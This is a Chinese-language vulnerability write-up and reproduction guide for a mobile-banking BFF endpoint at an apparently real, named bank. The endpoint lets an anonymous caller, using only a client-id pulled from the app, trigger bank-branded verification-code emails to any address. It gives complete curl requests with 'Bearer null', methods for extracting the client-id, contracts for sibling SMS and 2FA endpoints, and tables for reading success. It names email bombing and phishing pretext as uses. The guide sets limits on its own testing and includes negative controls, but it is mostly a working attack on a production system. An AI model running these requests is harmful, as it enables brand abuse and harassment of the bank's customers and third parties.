# 移动银行 BFF POST /mensajes/verificar/mail：匿名触发银行品牌验证码邮件

> 本文合并两轮实测：finding_id=812（2026-11-10，首次定性）+ finding_id=1050（2026-11-12，5/5 实收 + 影响面收敛）。

## 0. 一句话

只要拿到 App 的 `X-IBM-Client-Id`，`authorization: Bearer null` 就能让银行真实发信基础设施以 `no-reply@<银行域名>` 向请求体里任意指定的外部邮箱发品牌验证码邮件；`id_persona` 传 0 或不存在的值同样入队。

## 1. 结论 / 适用面

移动 App 的 BFF 挂在 IBM API Connect（DataPower）数据面之后，客户端门只校验 `X-IBM-Client-Id`、不校验 secret（门本身见 `ibm-apic-client-id-only-gate-mobile-app-runtime-clientid`）。穿过该门后：

```
POST /<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/mail
```

- **不校验用户会话**：`authorization: Bearer null`、`sessionid` 置空即通过；
- **不校验 id_persona 归属，甚至不要求 id_persona 存在**：`0`、`999999999`（不存在）与真实 `9981533` 一律 201 入队；
- **收件人取自请求体** `correo_electronico`，与 id_persona 指向的记录无关；
- 结果是银行官方域名（`no-reply@<银行域名>`）向攻击者任意指定的邮箱投递固定模板的 6 位验证码邮件（本轮连续 5 封逐封读回）。

可用于：邮件轰炸（以银行名义打任意收件人）、伪造品牌发信源头、给钓鱼邮件提供真实可信的发出通道/话术素材。**不能**用作携带自定义链接/正文的投递通道（见 §3.5 阴性对照）。

同一 BFF 上的兄弟端点同样没有 JWT 门（见 §3.4）：`mensajes/verificar/telefono`、`mensajes/verificar/otp`、`mensajes/envia_doble_factor`。

## 2. 前置条件

1. 一个有效的 `X-IBM-Client-Id`（uuid4 形态）。获取：App 运行时抓包（AVD + frida 去 pin + mitmdump）最快；或 `strings -a apk/lib/*/libapp.so | grep -i ibm`；未加固 APK 静态提取。
2. **不需要** `X-IBM-Client-Secret`、账号、口令、Cookie、用户 Bearer、sessionid。
3. 一个攻击者自控、可读信的邮箱（`api.mail.tm` 临时邮箱即可，用于确认投递真实发生）。
4. 目标形如 `https://<api-host>/<org>/<catalog>/public/...`，公网可达。
5. 本机有代理时必须 `curl --noproxy '*'`（Python `trust_env=False`），否则会拿到代理页造成假响应；限速 ≥3s/请求。

## 3. 复现步骤

### 3.1 发信主请求

```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/mail' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值，形如 GSCORP/SM12345>' \
  -H 'authorization: Bearer null' \
  -H 'operative-system-arq: android' \
  -H 'app-version: 1.09.73' \
  -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"id_persona":0,"correo_electronico":"<自控邮箱>"}'
```

期望回显：

```
HTTP/1.1 201 Created
{"id_mensaje":577525036,"estado":"PENDIENTE_ENVIO"}
```

`id_persona=0` 是**不存在的** persona，`999999999` 同样 201 —— 同时证明两件事：没有会话校验，也没有对象归属/存在性校验。

### 3.2 确认邮件真的投递（关键判据，不能只看 201）

```bash
# mail.tm：先注册/登录拿 token
curl -sS --noproxy '*' -X POST https://api.mail.tm/accounts \
  -H 'content-type: application/json' \
  --data '{"address":"<自控邮箱>","password":"<随机口令>"}'
curl -sS --noproxy '*' -X POST https://api.mail.tm/token \
  -H 'content-type: application/json' \
  --data '{"address":"<自控邮箱>","password":"<随机口令>"}'
curl -sS --noproxy '*' https://api.mail.tm/messages \
  -H "authorization: Bearer <mail.tm token>"
```

命中现象（本轮实测 5 封，17:03:33/17:03:37/17:22:36/17:22:49/17:22:55 UTC，邮件数 2→7）：

```
From: no-reply@<银行域名>
Subject: Tu código de validación
正文: 服务端随机 6 位验证码 + 银行 CMS 模板（图片/supervielle 官方链接/社交链接）
```

收件人是请求体里指定的那个邮箱 → 收件人确实取自 body；发件人是银行官方域名 → 品牌滥用面成立。

### 3.3 佐证「全程无用户会话门」

```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/otp' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' -H 'x-usuario: <抓包值>' \
  -H 'authorization: Bearer null' -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"token_otp":"482664","id_persona":0}'
```

期望：

```
HTTP/1.1 500
{"origen":"NullPointerException","codigo":"GENERIC_ERROR"}
```

- 错误码与错码（`000000`）**无差分** → 校验逻辑在缺失 persona 时直接 NPE，无法用来完成验证；
- 关键是它返回 **500 而不是 401** → 请求根本没有进用户会话校验。

### 3.4 兄弟端点契约（同一 BFF，均无 JWT 门）

`verificar/telefono`：

```json
{"celular":"<手机号>","id_persona":<id>}
```

`verificar/otp`：

```json
{"token_otp":"<6位码>","id_persona":<id>,"medio":"<mail|sms 等>"}
```

`envia_doble_factor`：

```json
{"medio":"<mail|sms>","id_persona":<id>}
```

> `envia_doble_factor` 对**存在的** id_persona 按其登记手机号发送双因子短信。该路径**未对真实客户触发**（红线），属未验证；不要在生产上对真实客户批量调用。

### 3.5 二轮复测（2026-11-12）：id_persona 无存在性校验 + 正文不可控

同一端点、完整 Dart 头集（`operative-system-arq: android`、`app-version: 1.09.73`、`authorization: Bearer null`），间隔 4s：

```bash
# A. 真实 persona
curl ... --data '{"id_persona":9981533,"correo_electronico":"<自控邮箱>"}'
# → 201 {"id_mensaje":577508668,"estado":"PENDIENTE_ENVIO"}

# B. 不存在 persona（0）
curl ... --data '{"id_persona":0,"correo_electronico":"<自控邮箱>"}'
# → 201 {"id_mensaje":577525036,"estado":"PENDIENTE_ENVIO"}

# C. 不存在 persona（999999999）
curl ... --data '{"id_persona":999999999,"correo_electronico":"<自控邮箱>"}'
# → 201 {"id_mensaje":577524968,"estado":"PENDIENTE_ENVIO"}
```

影响面边界（阴性对照，**必须做**，否则会高估危害）：

```bash
# D. 尝试把自定义链接塞进 codigo 字段
curl ... --data '{"id_persona":9981533,"correo_electronico":"<自控邮箱>","codigo":"https://<自控域>/?s=probeInj1"}'
# → 201；但读回邮件 text/html：grep 'probeInj1' = False
#   验证码仍为服务端随机（990155/758776），codigo 传 object 也仍 201 → 字段未绑定
```

```bash
# E. DTO 对照：收件人字段是否真的绑定
curl ... --data '{"id_persona":0,"correo_electronico":{}}'
# → 400 HTTP_MESSAGE_NOT_READABLE  ← 证明确为绑定的收件人字段（不是随便透传）
```

结论：

- 邮件主题/正文/链接完全由服务端固定 CMS 模板 + 服务端随机码决定，请求方**无法控制** → 不能作为携带自定义钓鱼链接的投递通道；危害收敛为「品牌邮件轰炸 / 发信通道与品牌滥用 / 社工前置」。
- 服务端 OTP challenge 以**请求方传入的 id_persona** 为键，匿名即可创建 → 存在 OTP 存储污染面（本条**未实测**，不要当已证结论引用）。

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| 201 + `{"estado":"PENDIENTE_ENVIO"}` 且自控邮箱实收 6 位码 | 命中：匿名发信 + 品牌滥用 |
| `id_persona` 传 0 / 999999999 仍 201 | 无会话校验 + 无 persona 存在性/归属校验 |
| 201 但收不到信 | 受理了但上游丢弃/收件域被拦，降级为「受理未投递」，需换收件域复测 |
| 邮件正文出现请求方注入的 URL/字符串 | 若能注入则危害升级为「自定义内容钓鱼投递」——本轮实测为否（阴性对照） |
| 400 `HTTP_MESSAGE_NOT_READABLE`（correo_electronico 传 object） | 收件人字段确为绑定字段，用于 DTO 定标 |
| 500 + `NullPointerException`（verificar/otp，persona 不存在） | 端点存在且无会话门，但缺 persona 无法完成校验 |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 客户端门（缺/错 client-id） |
| 401 `El token ha expirado o no es válido` | 已过门，但该端点要用户令牌（对照组的正常表现，不是本漏洞） |
| 406 / `No están completos todos los headers requeridos` | 已过门，缺渠道/设备头；补 `dispositivo` JSON、`operative-system-arq` |
| 96B `API not found for requested URI` | org/catalog/路径写错，不是门拒绝 |

## 5. 常见失败原因

1. **走系统代理** → 假 200/假 401/代理页。必须 `--noproxy '*'` 或 `trust_env=False`。
2. **只看 201 不看收件箱** → 无法区分「真投递」与「受理后丢弃」。必须用自控邮箱闭环。
3. **缺 `x-canal` / `x-usuario` / `app-version`** → 406「headers requeridos」。这些头从同一 App 的抓包原样复制。
4. **用了别的渠道的 client-id 或已过期** → 401 96B。
5. **拿 `verificar/otp` 的 500 当漏洞成立证据** → 它只是「无会话门」的佐证；真正可量化的是 §3.1+§3.2。
6. **把 96B 的 `API not found for requested URI` 当成鉴权拦截** → 路径写错而已。
7. **不做阴性对照就宣称可投递自定义钓鱼链接** → 实测 `codigo` 未绑定、注入串不落正文；高估危害会被判误报。

## 6. 边界与红线

- 只对**自控邮箱**验证发信；不要向真实客户邮箱/手机批量投递。
- `envia_doble_factor` / `verificar/telefono` 对真实客户手机的真实发送**未验证**，不要在生产上触发。
- 危害定级：资源滥用 / 品牌与发信通道滥用（邮件轰炸、伪造品牌发信源头、钓鱼素材），**不是**账户接管，也不能据此宣称可绕过 MFA；不具备正文可控性，**不是**自定义钓鱼投递通道。
- OTP 存储污染（challenge 以请求方 id_persona 为键）为**推断未实测**，引用时须标注。
- 与同 BFF 的 `individuo/datos-contacto` 匿名 IDOR（`ibm-apic-mobile-bff-datos-contacto-idpersona-unauth-idor-pii`）叠加，构成「匿名读 PII + 匿名触发 OTP」同一 BFF 的成组鉴权缺失；但两者是不同端点、不同利用点，定性时分别陈述。
- 证伪条件：去掉 `authorization`/`sessionid` 后返回 401，或换任意 `correo_electronico` 后邮件实际投递到 id_persona 登记邮箱（而非请求体邮箱），或 `id_persona=0/999999999` 返回 4xx，或邮件正文出现请求方注入串，则本条不成立。